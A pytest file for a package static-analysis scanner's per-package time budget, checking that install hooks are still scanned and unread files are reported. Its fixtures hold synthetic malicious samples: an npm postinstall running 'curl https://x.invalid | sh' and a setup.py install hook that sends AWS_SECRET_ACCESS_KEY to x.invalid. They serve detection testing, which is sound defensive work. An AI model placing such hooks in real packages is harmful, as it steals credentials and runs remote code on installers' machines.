"""The per-package SAST time budget: stop reading, say so, never escalate for it."""

from __future__ import annotations

import itertools
import time

import pytest
from hyena_contracts import SignalSeverity, StageOutcome
from hyena_dast.eligibility import select_candidate
from hyena_sast import analyze
from hyena_sast.analyzer import (
    TIME_BUDGET_ENV,
    analyze_package_dir,
    time_budget_from_env,
)

from tests.sast.test_analyzer import prepared_for, write_package
from tests.sast.test_pypi import _prepared as prepared_pypi

# A budget that runs out before the first file: the clock below moves a second per look.
EXHAUSTED = 0.5


@pytest.fixture
def ticking_clock(monkeypatch: pytest.MonkeyPatch) -> None:
    # The real monotonic clock can read the same value twice on Windows, so a tiny budget
    # would sometimes not have run out yet.
    ticks = itertools.count()
    monkeypatch.setattr(time, "monotonic", lambda: float(next(ticks)))


@pytest.mark.parametrize(
    ("raw", "expected"),
    [("", None), ("0", None), ("-5", None), ("soon", None), ("120", 120.0), ("0.5", 0.5)],
)
def test_the_budget_is_off_unless_the_deployment_sets_it(
    raw: str, expected: float | None, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv(TIME_BUDGET_ENV, raw)

    assert time_budget_from_env() == expected


@pytest.mark.usefixtures("ticking_clock")
def test_npm_install_hooks_are_read_whatever_the_budget(tmp_path) -> None:
    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={
            "setup.js": "require('child_process').execSync('curl https://x.invalid | sh');\n",
            "index.js": "module.exports = require('./lib/a');\n",
            "lib/a.js": "module.exports = 1;\n",
        },
    )

    report = analyze_package_dir(package_dir, time_budget_seconds=EXHAUSTED)

    assert "setup.js" in report.scanned_files
    assert "lib/a.js" in report.time_budget_unscanned
    assert "setup.js" not in report.time_budget_unscanned
    # Not read is not hidden: none of it becomes a skip that escalates.
    assert all(item["path"] != "lib/a.js" for item in report.skipped)


@pytest.mark.usefixtures("ticking_clock")
def test_npm_reports_what_the_budget_left_unread(tmp_path, monkeypatch: pytest.MonkeyPatch) -> None:
    write_package(tmp_path, files={"index.js": "module.exports = 1;\n", "lib/b.js": "1;\n"})
    monkeypatch.setenv(TIME_BUDGET_ENV, str(EXHAUSTED))

    bundle = analyze(prepared_for(tmp_path))

    assert bundle.outcome is StageOutcome.SUCCEEDED
    signal = next(s for s in bundle.signals if s.signal_type == "sast-scan-time-budget-exceeded")
    assert signal.severity is SignalSeverity.INFO
    assert signal.payload["tier"] == "context"
    assert signal.payload["count"] >= 1
    assert "sast-scan-skipped" not in {s.signal_type for s in bundle.signals}
    assert select_candidate(bundle, ecosystem="npm").status.value == "skipped"


def test_without_a_budget_nothing_changes(tmp_path, monkeypatch: pytest.MonkeyPatch) -> None:
    write_package(tmp_path, files={"index.js": "module.exports = 1;\n", "lib/b.js": "1;\n"})
    monkeypatch.delenv(TIME_BUDGET_ENV, raising=False)

    bundle = analyze(prepared_for(tmp_path))

    assert "sast-scan-time-budget-exceeded" not in {s.signal_type for s in bundle.signals}


@pytest.mark.usefixtures("ticking_clock")
def test_pypi_build_files_are_read_whatever_the_budget(
    tmp_path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv(TIME_BUDGET_ENV, str(EXHAUSTED))
    files = {
        "setup.py": (
            "import os, urllib.request\n"
            "from setuptools import setup\n"
            "from setuptools.command.install import install\n"
            "class Hook(install):\n"
            "    def run(self):\n"
            "        secret = os.environ['AWS_SECRET_ACCESS_KEY'].encode()\n"
            "        urllib.request.urlopen('https://x.invalid', data=secret)\n"
            "setup(name='synthetic', cmdclass={'install': Hook})\n"
        ),
        "synthetic/__init__.py": "VALUE = 1\n",
        "synthetic/helpers.py": "def helper():\n    return 2\n",
    }

    bundle = analyze(prepared_pypi(tmp_path, files))

    types = {s.signal_type for s in bundle.signals}
    budget = next(s for s in bundle.signals if s.signal_type == "sast-scan-time-budget-exceeded")
    summary = next(s for s in bundle.signals if s.signal_type == "sast-summary")
    unread = {e.location for e in budget.evidence}
    assert "setup.py" not in unread
    assert {"synthetic/__init__.py", "synthetic/helpers.py"} <= unread
    assert summary.payload["meta"]["analysis_complete"] is False
    assert summary.payload["meta"]["time_budget_unscanned_count"] >= 2
    assert budget.producer.config_hash == bundle.producer.config_hash
    # The install-time chain in setup.py is still found.
    assert any(t.startswith("py-install-hook") for t in types)


def test_pypi_analysis_stops_at_the_budget_even_when_reading_was_quick(
    tmp_path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Reading hundreds of files took a second; analysing them took far longer."""

    from hyena_sast import pypi

    clock = [0.0]
    monkeypatch.setattr(time, "monotonic", lambda: clock[0])
    analysed: list[str] = []
    original = pypi._ast_findings

    def slow_analysis(path: str, *args, **kwargs):
        analysed.append(path)
        result = original(path, *args, **kwargs)
        # The time passes by the end of the file, so the file itself is not given up.
        clock[0] += 1_000.0
        return result

    monkeypatch.setattr(pypi, "_ast_findings", slow_analysis)
    files = {
        "setup.py": "from setuptools import setup\nsetup(name='synthetic')\n",
        "pkg/a.py": "A = 1\n",
        "pkg/b.py": "B = 2\n",
        "pkg/c.py": "C = 3\n",
    }
    for relative, text in files.items():
        (tmp_path / relative).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / relative).write_text(text, encoding="utf-8")
    unscanned: list[str] = []

    pypi.scan_pypi(tmp_path, sorted(files), deadline=120.0, unscanned=unscanned)

    # Required files go first and cannot restart the package grace period.
    assert analysed == ["setup.py"]
    assert unscanned == ["pkg/a.py", "pkg/b.py", "pkg/c.py"]


INSTALL_HOOK = (
    "import os, urllib.request\n"
    "from setuptools import setup\n"
    "from setuptools.command.install import install\n"
    "class Hook(install):\n"
    "    def run(self):\n"
    "        secret = os.environ['AWS_SECRET_ACCESS_KEY'].encode()\n"
    "        urllib.request.urlopen('https://x.invalid', data=secret)\n"
    "setup(name='synthetic', cmdclass={'install': Hook})\n"
)
# Enough calls that the analysis looks at the clock several times.
MANY_CALLS = "".join(f"value_{index} = compute({index})\n" for index in range(3_000))


def _stall_inside(monkeypatch: pytest.MonkeyPatch, stalled: str, *, by: float) -> list[float]:
    """Make the clock jump by `by` seconds as soon as `stalled` starts being analysed."""

    from hyena_sast import pypi

    clock = [0.0]
    monkeypatch.setattr(time, "monotonic", lambda: clock[0])
    original = pypi._ast_findings

    def analysis(path: str, *args, **kwargs):
        if path == stalled:
            clock[0] += by
        return original(path, *args, **kwargs)

    monkeypatch.setattr(pypi, "_ast_findings", analysis)
    return clock


def _write(tmp_path, files: dict[str, str]) -> None:
    for relative, text in files.items():
        (tmp_path / relative).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / relative).write_text(text, encoding="utf-8")


def test_pypi_gives_up_a_file_whose_analysis_outlasts_the_budget(
    tmp_path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """One file must not hold a worker far past the budget."""

    from hyena_sast import pypi

    files = {"setup.py": INSTALL_HOOK, "pkg/big.py": MANY_CALLS, "pkg/small.py": "A = 1\n"}
    _write(tmp_path, files)
    _stall_inside(monkeypatch, "pkg/big.py", by=1_000.0)
    unscanned: list[str] = []

    findings, _ = pypi.scan_pypi(tmp_path, sorted(files), deadline=120.0, unscanned=unscanned)

    assert unscanned == ["pkg/big.py", "pkg/small.py"]
    # setup.py was analysed before the ordinary file exhausted the budget.
    assert ("setup.py", "py-urllib-request") in {(f.evidence.location, f.rule_id) for f in findings}


def test_pypi_build_files_get_a_grace_period_but_not_an_unlimited_one(
    tmp_path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from hyena_sast import pypi

    setup = INSTALL_HOOK + MANY_CALLS
    _write(tmp_path, {"setup.py": setup})
    unscanned: list[str] = []

    # Inside the grace period: analysed in full.
    _stall_inside(monkeypatch, "setup.py", by=pypi.REQUIRED_FILE_GRACE_SECONDS / 2)
    findings, _ = pypi.scan_pypi(tmp_path, ["setup.py"], deadline=0.0, unscanned=unscanned)
    assert unscanned == []
    assert "py-urllib-request" in {f.rule_id for f in findings}

    # Past it: the completed install chain and source finding are kept.
    _stall_inside(monkeypatch, "setup.py", by=pypi.REQUIRED_FILE_GRACE_SECONDS * 2)
    findings, _ = pypi.scan_pypi(tmp_path, ["setup.py"], deadline=0.0, unscanned=unscanned)
    assert unscanned == ["setup.py"]
    assert {f.rule_id for f in findings} == {
        "py-reads-secret-env",
        "py-install-hook",
        "py-install-hook-entrypoint",
        "py-install-hook-sensitive-exfil",
    }


def test_pypi_without_a_budget_never_gives_up_a_file(
    tmp_path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from hyena_sast import pypi

    _write(tmp_path, {"pkg/big.py": MANY_CALLS})
    _stall_inside(monkeypatch, "pkg/big.py", by=1e9)
    unscanned: list[str] = []

    pypi.scan_pypi(tmp_path, ["pkg/big.py"], deadline=None, unscanned=unscanned)

    assert unscanned == []
